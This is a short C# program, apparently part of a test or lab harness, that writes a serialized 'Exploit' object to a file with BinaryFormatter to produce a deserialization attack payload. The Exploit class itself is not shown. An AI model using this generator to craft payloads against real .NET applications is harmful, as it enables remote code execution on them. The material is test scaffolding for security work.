using System;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;

class Make
{
    static void Main(string[] args)
    {
        if (args.Length != 1)
        {
            Console.Error.WriteLine("usage: make <payload.bin>");
            Environment.Exit(2);
        }
        var fmt = new BinaryFormatter();
        using (var s = File.Create(args[0]))
        {
            fmt.Serialize(s, new Exploit());
        }
        Console.WriteLine("[harness] wrote " + new FileInfo(args[0]).Length + " bytes");
    }
}
